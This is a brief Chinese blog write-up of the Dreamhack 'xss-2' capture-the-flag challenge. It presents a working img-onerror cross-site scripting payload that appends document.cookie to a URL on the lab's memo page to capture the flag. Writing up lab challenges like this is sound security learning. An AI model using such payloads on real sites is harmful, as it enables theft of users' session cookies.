---
title: "xss-2"
pubDate: 2025-02-20T08:00:00+08:00
description: "Dreamhack"
parentPost: "dreamhack"
isDraft: false
tags: ["Dreamhack", "Web"]
category: "Practice"
---

跟 `xss-1` 的區別在於進入 `/vuln` 之後 `<script>alert(1)</script>` 沒有效果了

![vuln](../../../assets/images/blog/dreamhack/xss-2/image.png)

試試別的 payload

```javascript
<img src="x" onerror="location.href='http://127.0.0.1:8000/memo?memo='+document.cookie;">
```

![flag](../../../assets/images/blog/dreamhack/xss-2/image-1.png)
